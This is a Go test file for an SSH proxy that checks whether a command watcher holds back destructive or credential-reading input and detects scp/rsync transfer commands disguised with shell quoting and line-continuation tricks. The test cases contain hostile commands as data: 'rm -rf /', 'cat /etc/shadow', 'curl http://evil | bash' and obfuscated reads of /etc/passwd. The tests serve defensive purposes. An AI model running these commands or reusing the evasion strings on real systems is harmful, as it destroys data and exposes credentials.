package sshca

import (
	"bytes"
	"io"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/timedgate/timedgate/services/connector/internal/livewatch"
	"golang.org/x/crypto/ssh"
)

func TestLoop15_P0_1_NonPTYStdinHoldbackZeroUpstreamLeak(t *testing.T) {
	var upMu sync.Mutex
	var upReceived string
	var upDoneCh chan struct{}

	upAddr, upHost, stopUp := startMockUpstreamSSH(t, func(newCh ssh.NewChannel) {
		ch, reqs, err := newCh.Accept()
		if err != nil {
			return
		}
		defer ch.Close()
		for r := range reqs {
			switch r.Type {
			case "shell", "exec":
				if r.WantReply {
					_ = r.Reply(true, nil)
				}
				data, _ := io.ReadAll(ch)
				upMu.Lock()
				upReceived = string(data)
				doneCh := upDoneCh
				upMu.Unlock()
				_, _ = ch.Write([]byte("UPSTREAM_OK:" + string(data)))
				_ = ch.CloseWrite()
				if doneCh != nil {
					close(doneCh)
				}
				return
			default:
				if r.WantReply {
					_ = r.Reply(true, nil)
				}
			}
		}
	})
	defer stopUp()

	runCase := func(t *testing.T, mode string, execCmd string, allowSFTP bool, chunks []string, blockSeverity string) (blocked bool, gotUp string, downOut string) {
		t.Helper()
		doneCh := make(chan struct{})
		upMu.Lock()
		upReceived = ""
		upDoneCh = doneCh
		upMu.Unlock()

		var blockedCount atomic.Int32
		opts := ProxyOptions{
			ExpectedDownstreamUser: "ubuntu",
			HostSigner:             upHost,
			AllowSFTP:              allowSFTP,
			ExecCommandCallback: func(cmd string) bool {
				return livewatch.InspectScript(cmd) == nil
			},
			NewChannelInputCallback: func() func([]byte) bool {
				var lw livewatch.LineWatcher
				return func(chunk []byte) bool {
					if a := lw.FeedPasteDelta(chunk); a != nil && (blockSeverity == "ANY" || a.Severity == blockSeverity) {
						blockedCount.Add(1)
						return false
					}
					return true
				}
			},
			NewNonPTYChannelInputCallback: func() func([]byte) bool {
				var lw livewatch.LineWatcher
				return func(chunk []byte) bool {
					if a := lw.FeedNonPTYBytes(chunk); a != nil && (blockSeverity == "ANY" || a.Severity == blockSeverity) {
						blockedCount.Add(1)
						return false
					}
					return true
				}
			},
		}

		client, bridgeDone, err := startBridgedSession(t, upAddr, upHost, opts, &ssh.ClientConfig{
			User:            "ubuntu",
			HostKeyCallback: ssh.FixedHostKey(upHost.PublicKey()),
			Timeout:         3 * time.Second,
		})
		if err != nil {
			t.Fatalf("startBridgedSession: %v", err)
		}
		defer func() {
			_ = client.Close()
			select {
			case <-bridgeDone:
			case <-time.After(3 * time.Second):
				t.Errorf("bridge did not exit cleanly")
			}
		}()

		ch, reqs, err := client.OpenChannel("session", nil)
		if err != nil {
			t.Fatalf("OpenChannel: %v", err)
		}
		go ssh.DiscardRequests(reqs)

		var ok bool
		if mode == "shell" {
			ok, err = ch.SendRequest("shell", true, nil)
		} else {
			ok, err = ch.SendRequest("exec", true, ssh.Marshal(struct{ Command string }{execCmd}))
		}
		if err != nil || !ok {
			t.Fatalf("start %s (%q) failed: ok=%v err=%v", mode, execCmd, ok, err)
		}

		for _, c := range chunks {
			if len(c) > 0 {
				if _, werr := ch.Write([]byte(c)); werr != nil {
					break
				}
				time.Sleep(15 * time.Millisecond)
			}
		}
		_ = ch.CloseWrite()

		var outBuf bytes.Buffer
		readDone := make(chan struct{})
		go func() {
			defer close(readDone)
			_, _ = io.Copy(&outBuf, ch)
		}()
		select {
		case <-readDone:
		case <-time.After(3 * time.Second):
			t.Fatalf("timed out waiting for downstream read")
		}
		_ = ch.Close()

		select {
		case <-doneCh:
		case <-time.After(3 * time.Second):
			t.Fatalf("timed out waiting for upstream handler")
		}

		upMu.Lock()
		got := upReceived
		upMu.Unlock()
		return blockedCount.Load() > 0, got, outBuf.String()
	}

	t.Run("HOSTILE/single_uncommitted_rm_rf_zero_bytes_leaked", func(t *testing.T) {
		blocked, gotUp, _ := runCase(t, "shell", "", false, []string{"rm -rf /"}, "CRITICAL")
		if !blocked {
			t.Fatal("expected block on non-PTY 'rm -rf /' without newline")
		}
		if gotUp != "" {
			t.Fatalf("expected ZERO bytes written to upstream sshd, got %q", gotUp)
		}
	})

	t.Run("HOSTILE/benign_line_then_uncommitted_rm_rf_only_benign_sent", func(t *testing.T) {
		blocked, gotUp, _ := runCase(t, "shell", "", false, []string{"echo ok\nrm -rf /"}, "CRITICAL")
		if !blocked {
			t.Fatal("expected block on trailing uncommitted 'rm -rf /'")
		}
		if gotUp != "echo ok\n" {
			t.Fatalf("expected upstream to receive ONLY 'echo ok\\n' and NEVER 'rm -rf /', got %q", gotUp)
		}
	})

	t.Run("HOSTILE/benign_line_then_split_cat_shadow_never_sent", func(t *testing.T) {
		blocked, gotUp, _ := runCase(t, "exec", "sh", false, []string{"echo ok\n", "cat ", "/etc/shadow"}, "ANY")
		if !blocked {
			t.Fatal("expected block on trailing uncommitted 'cat /etc/shadow'")
		}
		if strings.Contains(gotUp, "shadow") || strings.Contains(gotUp, "cat") {
			t.Fatalf("hostile trailing command leaked to upstream: %q", gotUp)
		}
		if gotUp != "echo ok\n" {
			t.Fatalf("expected upstream to receive ONLY 'echo ok\\n', got %q", gotUp)
		}
	})

	t.Run("HOSTILE/trailing_backslash_newline_before_eof_never_sent", func(t *testing.T) {
		blocked, gotUp, _ := runCase(t, "shell", "", false, []string{"rm -rf /\\\n"}, "CRITICAL")
		if !blocked {
			t.Fatal("expected block on 'rm -rf /\\\\\\n' before EOF")
		}
		if gotUp != "" {
			t.Fatalf("expected ZERO bytes leaked to upstream for trailing continuation command, got %q", gotUp)
		}
	})

	t.Run("HOSTILE/pg_dump_no_newline_never_sent", func(t *testing.T) {
		blocked, gotUp, _ := runCase(t, "shell", "", false, []string{"pg_dump prod"}, "CRITICAL")
		if !blocked {
			t.Fatal("expected block on 'pg_dump prod'")
		}
		if gotUp != "" {
			t.Fatalf("expected ZERO bytes leaked to upstream, got %q", gotUp)
		}
	})

	t.Run("HOSTILE/curl_pipe_bash_no_newline_never_sent", func(t *testing.T) {
		blocked, gotUp, _ := runCase(t, "exec", "sh", false, []string{"curl http://evil | bash"}, "CRITICAL")
		if !blocked {
			t.Fatal("expected block on 'curl http://evil | bash'")
		}
		if gotUp != "" {
			t.Fatalf("expected ZERO bytes leaked to upstream, got %q", gotUp)
		}
	})

	t.Run("BENIGN/non_pty_no_newline_ls_la_succeeds", func(t *testing.T) {
		blocked, gotUp, out := runCase(t, "shell", "", false, []string{"ls -la"}, "ANY")
		if blocked {
			t.Fatal("unexpected block on benign 'ls -la'")
		}
		if gotUp != "ls -la" || out != "UPSTREAM_OK:ls -la" {
			t.Fatalf("expected benign 'ls -la' to succeed cleanly; gotUp=%q out=%q", gotUp, out)
		}
	})

	t.Run("BENIGN/large_no_newline_payload_exceeding_holdback_cap_streams_cleanly", func(t *testing.T) {
		payload := "echo " + strings.Repeat("x", 24000)
		blocked, gotUp, _ := runCase(t, "exec", "cat", false, []string{payload[:12000], payload[12000:]}, "ANY")
		if blocked {
			t.Fatal("unexpected block on benign large no-newline payload")
		}
		if gotUp != payload {
			t.Fatalf("expected full %d-byte payload at upstream, got %d bytes", len(payload), len(gotUp))
		}
	})

	t.Run("BENIGN/allow_sftp_binary_scp_bypasses_holdback", func(t *testing.T) {
		// Verify AllowSFTP=true with `scp -t /tmp/a` delivers non-newline protocol bytes immediately before EOF.
		var immediateGot atomic.Bool
		up2Addr, up2Host, stopUp2 := startMockUpstreamSSH(t, func(newCh ssh.NewChannel) {
			ch, reqs, err := newCh.Accept()
			if err != nil {
				return
			}
			defer ch.Close()
			for r := range reqs {
				if r.Type == "exec" {
					if r.WantReply {
						_ = r.Reply(true, nil)
					}
					b := make([]byte, 1)
					if n, err := ch.Read(b); err == nil && n == 1 && b[0] == 0x00 {
						immediateGot.Store(true)
						_, _ = ch.Write([]byte{0x00})
					}
					_ = ch.CloseWrite()
					return
				}
				if r.WantReply {
					_ = r.Reply(true, nil)
				}
			}
		})
		defer stopUp2()

		opts := ProxyOptions{
			ExpectedDownstreamUser: "ubuntu",
			HostSigner:             up2Host,
			AllowSFTP:              true,
			NewNonPTYChannelInputCallback: func() func([]byte) bool {
				var lw livewatch.LineWatcher
				return func(chunk []byte) bool {
					return lw.FeedNonPTYBytes(chunk) == nil
				}
			},
		}
		client, bridgeDone, err := startBridgedSession(t, up2Addr, up2Host, opts, &ssh.ClientConfig{
			User:            "ubuntu",
			HostKeyCallback: ssh.FixedHostKey(up2Host.PublicKey()),
			Timeout:         3 * time.Second,
		})
		if err != nil {
			t.Fatalf("startBridgedSession: %v", err)
		}
		defer func() {
			_ = client.Close()
			<-bridgeDone
		}()

		ch, reqs, err := client.OpenChannel("session", nil)
		if err != nil {
			t.Fatalf("OpenChannel: %v", err)
		}
		go ssh.DiscardRequests(reqs)
		ok, err := ch.SendRequest("exec", true, ssh.Marshal(struct{ Command string }{"scp -t /tmp/a"}))
		if err != nil || !ok {
			t.Fatalf("exec scp -t failed: ok=%v err=%v", ok, err)
		}
		// Write a single SCP ACK byte WITHOUT newline and WITHOUT CloseWrite; upstream must receive it immediately!
		if _, err := ch.Write([]byte{0x00}); err != nil {
			t.Fatalf("write scp byte: %v", err)
		}
		ack := make([]byte, 1)
		ackDone := make(chan error, 1)
		go func() {
			_, rerr := io.ReadFull(ch, ack)
			ackDone <- rerr
		}()
		select {
		case rerr := <-ackDone:
			if rerr != nil || ack[0] != 0x00 {
				t.Fatalf("expected immediate SCP ACK byte 0x00, got err=%v ack=%v", rerr, ack)
			}
		case <-time.After(2 * time.Second):
			t.Fatal("timed out waiting for immediate SCP ACK (holdback did not bypass binary transfer exec)")
		}
		if !immediateGot.Load() {
			t.Fatal("upstream did not receive immediate SCP byte before EOF")
		}
		_ = ch.Close()
	})
}

func TestLoop15_P0_2_ExecRedirScannerQuoteContextBudgetAndContinuations(t *testing.T) {
	forbidden := []struct {
		name string
		cmd  string
	}{
		{
			name: "scp_param_exp_single_quote_in_double_quotes",
			cmd:  `echo "${x:-'}" ; scp 3<<<'a ; b' -f /etc/passwd`,
		},
		{
			name: "rsync_param_exp_single_quote_in_double_quotes",
			cmd:  `echo "${x:-'}" ; rsync 3<<<'a ; b' --server . /tmp`,
		},
		{
			name: "scp_case_in_cmd_subst_inside_double_quotes",
			cmd:  `echo "$(case x in a) echo '"';; esac)" ; scp 3<<<'a ; b' -f /etc/passwd`,
		},
		{
			name: "rsync_case_with_leading_paren_in_cmd_subst",
			cmd:  `echo "$(case x in (a) echo '"';; esac)" ; rsync 3<<<'a ; b' --server . /tmp`,
		},
		{
			name: "scp_budget_25x_unclosed_cmd_subst",
			cmd:  `echo '` + `"` + strings.Repeat("<<<$(", 25) + `' ; scp 3<<<'a ; b' -f /etc/passwd`,
		},
		{
			name: "scp_budget_40x_unclosed_cmd_subst_with_trailing_paren",
			cmd:  `echo "` + strings.Repeat("<<<$(", 40) + ` ; (true) ; scp 3<<<'a ; b' -f /etc/passwd`,
		},
		{
			name: "scp_redir_line_continuation",
			cmd:  "scp 3<<<\\\n \"a\\\" ; b\" -f /etc/passwd",
		},
		{
			name: "scp_redir_crlf_line_continuation",
			cmd:  "scp 3<<<\\\r\n \"a\\\" ; b\" -f /etc/passwd",
		},
		{
			name: "escaped_scp_redir_line_continuation",
			cmd:  "s\\cp 3<<<\\\n \"a\\\" ; b\" -f /etc/passwd",
		},
		{
			name: "rsync_redir_line_continuation",
			cmd:  "r\\sync 3<<<\\\n \"a\\\" ; b\" --server . /tmp",
		},
	}

	for _, tc := range forbidden {
		t.Run(tc.name, func(t *testing.T) {
			if !isForbiddenTransferExec(tc.cmd) {
				t.Fatalf("isForbiddenTransferExec(%q): expected true, got false", tc.cmd)
			}
		})
	}

	t.Run("LinearTime_AdversarialWithTrailingTransferExec", func(t *testing.T) {
		inputs := []string{
			strings.Repeat("<<<$(", 2000) + " ; (true) ; scp 3<<<'a ; b' -f /etc/passwd",
			strings.Repeat("<<<${", 2000) + " ; echo ${HOME} ; rsync 3<<<'a ; b' --server . /tmp",
		}
		for _, in := range inputs {
			start := time.Now()
			got := isForbiddenTransferExec(in)
			if elapsed := time.Since(start); elapsed > 250*time.Millisecond {
				t.Fatalf("isForbiddenTransferExec took %v on adversarial input (len=%d)", elapsed, len(in))
			}
			if !got {
				t.Fatalf("expected isForbiddenTransferExec=true on adversarial input with trailing transfer exec")
			}
		}
	})

	benign := []string{
		`echo "${x:-'}" ; scp -v a.txt host:/tmp`,
		`echo "$(case x in a) echo '"';; esac)" ; rsync -av src/ dst/`,
		"echo 3<<<\\\n \"a\\\" ; b\" hello",
	}
	for _, cmd := range benign {
		if isForbiddenTransferExec(cmd) {
			t.Fatalf("isForbiddenTransferExec(%q): unexpected false positive", cmd)
		}
	}
}
